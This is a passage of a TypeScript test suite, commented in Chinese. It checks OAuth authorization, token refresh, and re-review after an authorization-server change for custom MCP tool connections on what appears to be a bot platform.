    // 草稿已用掉：同一完成码不能再探测，也不能走官方目录的别名确认
    expect((await probe({ url: OAUTH_URL, auth: "oauth2", draftId, completionCode })).status).toBe(
      409,
    );
    expect(
      (
        await callAs(MAYA, `/connections/drafts/${draftId}/confirm`, {
          method: "POST",
          body: { code: completionCode },
        })
      ).status,
    ).toBe(404);
    // 明文里只有 origin：完整 URL 与 token 只在密封凭据里
    const plain = await runInDurableObject(ownerStubOf(MAYA), (_i, state) =>
      JSON.stringify(state.storage.sql.exec("SELECT * FROM conn_mcp_servers").toArray()),
    );
    expect(plain).not.toContain("at-");

    const bot = await createBot("OAuth");
    await grant(connectionId, bot, "read");
    expect((await runTool(bot, SEARCH, { query: "x" })).errorCode).toBeNull();
    // access token 失效：401 后刷新一次重发，照常成功
    await control(FAKE_CUSTOM_MCP_HOST, "config", { expire: "1" });
    expect((await runTool(bot, SEARCH, { query: "y" })).errorCode).toBeNull();
    expect((await serverCalls()).map((entry) => entry.name)).toEqual([
      "search_notes",
      "search_notes",
    ]);
  });

  it("没有授权 / 完成码不对 / URL 与授权时不同 → authorization_required；授权服务器不合规 → auth_server_invalid", async () => {
    expect((await probe({ url: OAUTH_URL, auth: "oauth2" })).status).toBe(409);
    const started = await startOAuth({ url: OAUTH_URL, client: "mobile" });
    const { draftId, authorizeUrl } = await started.json<{
      draftId: string;
      authorizeUrl: string;
    }>();
    const completionCode = completionCodeOf(await consentAndCallback(authorizeUrl));
    const wrong = await probe({
      url: OAUTH_URL,
      auth: "oauth2",
      draftId,
      completionCode: "A".repeat(43),
    });
    expect(await wrong.json()).toEqual({ error: "authorization_required" });
    const otherUrl = await probe({ url: `${SERVER}/mcp`, auth: "oauth2", draftId, completionCode });
    expect(await otherUrl.json()).toEqual({ error: "authorization_required" });
    // 不提供受保护资源元数据的 server（/mcp）：不能用 OAuth
    const none = await startOAuth({ url: `${SERVER}/mcp`, client: "mobile" });
    expect(none.status).toBe(422);
    expect(await none.json()).toEqual({ error: "auth_server_invalid" });
  });

  it("重新授权时授权服务器换了：转待复核、整台 server 不可用；diff 列出新旧 origin，确认后放行并冻结新的", async () => {
    const { connectionId } = await addOAuth("toolbox", { search_notes: { level: "read" } });
    const bot = await createBot("Reauth");
    await grant(connectionId, bot, "read");
    // 受保护资源元数据改列另一台授权服务器：冻结的那台不再被列 ⇒ 刷新按授权失效（连接转 needs_reauth），不静默改连
    await control(FAKE_CUSTOM_MCP_HOST, "config", { as: "alt", expire: "1" });
    expect((await runTool(bot, SEARCH, { query: "x" })).errorCode).toBe("connection_unavailable");
    const connections = await (
      await callAs(MAYA, "/connections")
    ).json<{ connections: { connectionId: string; status: string }[] }>();
    expect(connections.connections.find((c) => c.connectionId === connectionId)?.status).toBe(
      "needs_reauth",
    );
    // 所有者重新授权（同官方目录的 Reconnect 入口）：换到新授权服务器
    const started = await callAs(MAYA, `/connections/mcp_toolbox/authorize`, {
      method: "POST",
      body: { bots: [], client: "mobile", connection: connectionId },
    });
    expect(started.status).toBe(200);
    const { authorizeUrl } = await started.json<{ authorizeUrl: string }>();
    expect(new URL(authorizeUrl).host).toBe(FAKE_CUSTOM_MCP_AUTH_HOST);
    const done = await consentAndCallback(authorizeUrl);
    expect(done.status).toBe(302);
    const view = await (
      await callAs(MAYA, `/connections/${connectionId}/mcp`)
    ).json<{ status: string; authOrigin: string; pendingAuthOrigin: string }>();
    expect(view).toMatchObject({
      status: "needs_review",
      authOrigin: SERVER,
      pendingAuthOrigin: `https://${FAKE_CUSTOM_MCP_AUTH_HOST}`,
    });
    // 复核前整台 server 不可用（连接已重新可用，tool 一律当作变了，不发请求）
    expect((await runTool(bot, SEARCH, { query: "x" })).errorCode).toBe("mcp_tool_changed");
    expect(await serverCalls()).toEqual([]);
    const diff = await (
      await callAs(MAYA, `/connections/${connectionId}/mcp/refresh`, { method: "POST", body: {} })
    ).json<{ snapshotHash: string; authOriginChange: { from: string; to: string } }>();
    expect(diff.authOriginChange).toEqual({
      from: SERVER,
      to: `https://${FAKE_CUSTOM_MCP_AUTH_HOST}`,
    });
    const refrozen = await callAs(MAYA, `/connections/${connectionId}/mcp`, {
      method: "PUT",
      body: { snapshotHash: diff.snapshotHash, tools: {} },
    });
    expect(await refrozen.json()).toMatchObject({
      status: "active",
      authOrigin: `https://${FAKE_CUSTOM_MCP_AUTH_HOST}`,
      pendingAuthOrigin: null,
    });
    expect((await runTool(bot, SEARCH, { query: "y" })).errorCode).toBeNull();
  });
});
